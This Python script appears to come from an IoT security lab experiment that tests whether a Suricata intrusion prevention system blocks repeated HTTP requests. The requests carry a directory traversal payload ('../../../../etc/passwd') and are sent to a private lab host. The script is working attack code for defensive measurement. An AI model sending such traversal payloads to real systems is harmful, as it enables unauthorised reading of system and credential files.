#!/usr/bin/env python3
"""
Edge IoT Security Evaluation Framework
Experiment: EXP04 - HTTP Path and Command Injection Evasion
Author: Bryan E. Cisneros Andrade
Description: Automated multi-run script utilizing low-level socket emulation 
             to inject dynamic directory traversal sequences within the URI path, 
             evaluating perimeter signature matching performance under evasion patterns.
"""

import socket
import time
import os
from datetime import datetime

TARGET_IP = "192.168.57.30"
TARGET_PORT = 5000
ITERACIONES = 10

def build_http_injection():
    # Low-level manual construction of an HTTP GET request containing directory traversal sequences
    uri = "/api/v1/status?file=../../../../etc/passwd"

    req = (
        f"GET {uri} HTTP/1.1\n"
        f"Host: {TARGET_IP}:{TARGET_PORT}\n"
        f"User-Agent: Kali-Attacker-Exploit-Engine\n"
        f"Accept: */*\n"
        f"Connection: close\n\n"
    )
    return req.encode('utf-8')

def launch_http_injection(iter_num):
    packet = build_http_injection()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(2.0)

    timestamp_str = None

    try:
        s.connect((TARGET_IP, TARGET_PORT))

        # CRITICAL METRIC SYNC: Capture exact injection timestamp prior to inline IPS enforcement
        start_time = datetime.now()
        timestamp_str = start_time.strftime('%Y-%m-%d %H:%M:%S.%f')[:-3]

        s.sendall(packet)
        
        # Force packet reading loop (blocking action triggers a timeout when IPS drops transit frames)
        s.recv(1024)  
        print(f"[+] [{iter_num}/10] HTTP Command/Path Injection transmitted (Full Stream Passed). Timestamp: {timestamp_str}")
        s.close()
        return timestamp_str
    except Exception as e:
        # OPTIMIZED MITIGATION CAPTURE: If packet was dispatched but timed out due to IPS enforcement, preserve timestamp
        if timestamp_str:
            print(f"[+] [{iter_num}/10] Attack Mitigated by inline IPS (Timeout Detected). Timestamp Saved: {timestamp_str}")
            s.close()
            return timestamp_str
        else:
            print(f"[-] [{iter_num}/10] Network or infrastructure exception prior to dispatch: {e}")
            s.close()
            return None

if __name__ == "__main__":
    print("============================================================")
    print("AUTOMATED MULTI-RUN EXECUTION - EXP04 (HTTP COMMAND/PATH INJECTION)")
    print("============================================================")

    timestamps = []

    for i in range(1, ITERACIONES + 1):
        ts = launch_http_injection(i)
        if ts:
            timestamps.append(ts)
        if i < ITERACIONES:
            print("[*] Waiting 12 seconds for Suricata engine state reset...")
            time.sleep(12)

    # PERSISTENT STORAGE MANAGEMENT: Serialize telemetry indices locally on the node filesystem first
    local_dir = "/home/vagrant/laboratorio_metricas"
    local_file = f"{local_dir}/timestamps_kali.txt"

    with open(local_file, "w") as f:
        for ts in timestamps:
            f.write(f"{ts}\n")

    # Secure creation of the deployment target directory and synchronization via privileged copy execution
    os.system("sudo mkdir -p /vagrant/evidencias/ataque_4")
    os.system(f"sudo cp {local_file} /vagrant/evidencias/ataque_4/timestamps_kali.txt")

    print("============================================================")
    print("[+] Experiment EXP04 completed. Standardized dataset exported successfully.")
    print("============================================================")